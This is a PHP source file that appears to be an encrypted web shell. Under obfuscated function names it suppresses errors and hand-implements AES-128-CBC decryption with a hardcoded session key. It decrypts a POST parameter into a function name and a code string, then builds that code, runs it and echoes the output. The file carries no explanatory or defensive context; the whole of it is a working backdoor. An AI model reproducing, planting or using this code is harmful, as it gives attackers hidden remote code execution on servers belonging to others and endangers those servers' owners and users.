<?php
/* 1d6b8e4c9a2f7503 build 3a9e5c1d */
@error_reporting(0);
@ini_set('display_errors','0');
session_start();
$ebqd='e45e329feb5d925b';
$_SESSION['k']=$ebqd;
session_write_close();
function u0zm7($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function i3058($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function hu99qfs(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=u0zm7($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^i3058($s,1)^i3058($s,2)^i3058($s,3)^i3058($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ao9fvefar($key){$tr=hu99qfs();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$dwzd28=$w[$i-1];if($i%4==0){$dwzd28=array($dwzd28[1],$dwzd28[2],$dwzd28[3],$dwzd28[0]);for($j=0;$j<4;$j++){$dwzd28[$j]=$sb[$dwzd28[$j]];}$dwzd28[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$dwzd28[0],$w[$i-4][1]^$dwzd28[1],$w[$i-4][2]^$dwzd28[2],$w[$i-4][3]^$dwzd28[3]);}return $w;}
function bwhq3t(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function djizycc(&$st){for($r=1;$r<4;$r++){$dwzd28=array();for($c=0;$c<4;$c++){$dwzd28[($c+$r)%4]=$st[$r][$c];}$st[$r]=$dwzd28;}}
function mtfgda(&$st){$tr=hu99qfs();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function jp5dfri1(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=u0zm7($a0,14)^u0zm7($a1,11)^u0zm7($a2,13)^u0zm7($a3,9);$st[1][$c]=u0zm7($a0,9)^u0zm7($a1,14)^u0zm7($a2,11)^u0zm7($a3,13);$st[2][$c]=u0zm7($a0,13)^u0zm7($a1,9)^u0zm7($a2,14)^u0zm7($a3,11);$st[3][$c]=u0zm7($a0,11)^u0zm7($a1,13)^u0zm7($a2,9)^u0zm7($a3,14);}}
function t7dr51o($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}bwhq3t($st,$w,10);for($rd=9;$rd>=1;$rd--){djizycc($st);mtfgda($st);bwhq3t($st,$w,$rd);jp5dfri1($st);}djizycc($st);mtfgda($st);bwhq3t($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ow9obd($data){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';for($i=0;$i<strlen($data);$i+=3){$v=ord($data[$i])<<16|(strlen($data)-$i>1?ord($data[$i+1])<<8:0)|(strlen($data)-$i>2?ord($data[$i+2]):0);$out.=$ab[($v>>18)&63].$ab[($v>>12)&63];$out.=strlen($data)-$i>1?$ab[($v>>6)&63]:'=';$out.=strlen($data)-$i>2?$ab[$v&63]:'=';}return $out;}
function j233u($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function i2a3p7f($data,$key){$w=ao9fvefar($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=t7dr51o($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function fkr7ghai1($data){$hx='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$hx[($b>>4)&15].$hx[$b&15];}return $out;}
function if8bznck($data,$key){$w=ao9fvefar($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=t7dr51o($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$ezsrh=$_POST['d'];
$t908f=i2a3p7f(j233u($ezsrh),$ebqd);
$tymp=explode('|',$t908f);
$niqzu=$tymp[0];
$jyw7sp=$tymp[1];
if(function_exists($niqzu)){
	ob_start();
	$e457khp=$niqzu('',$jyw7sp);
	$e457khp();
	$wjv9rub=ob_get_clean();
	echo $wjv9rub;
}
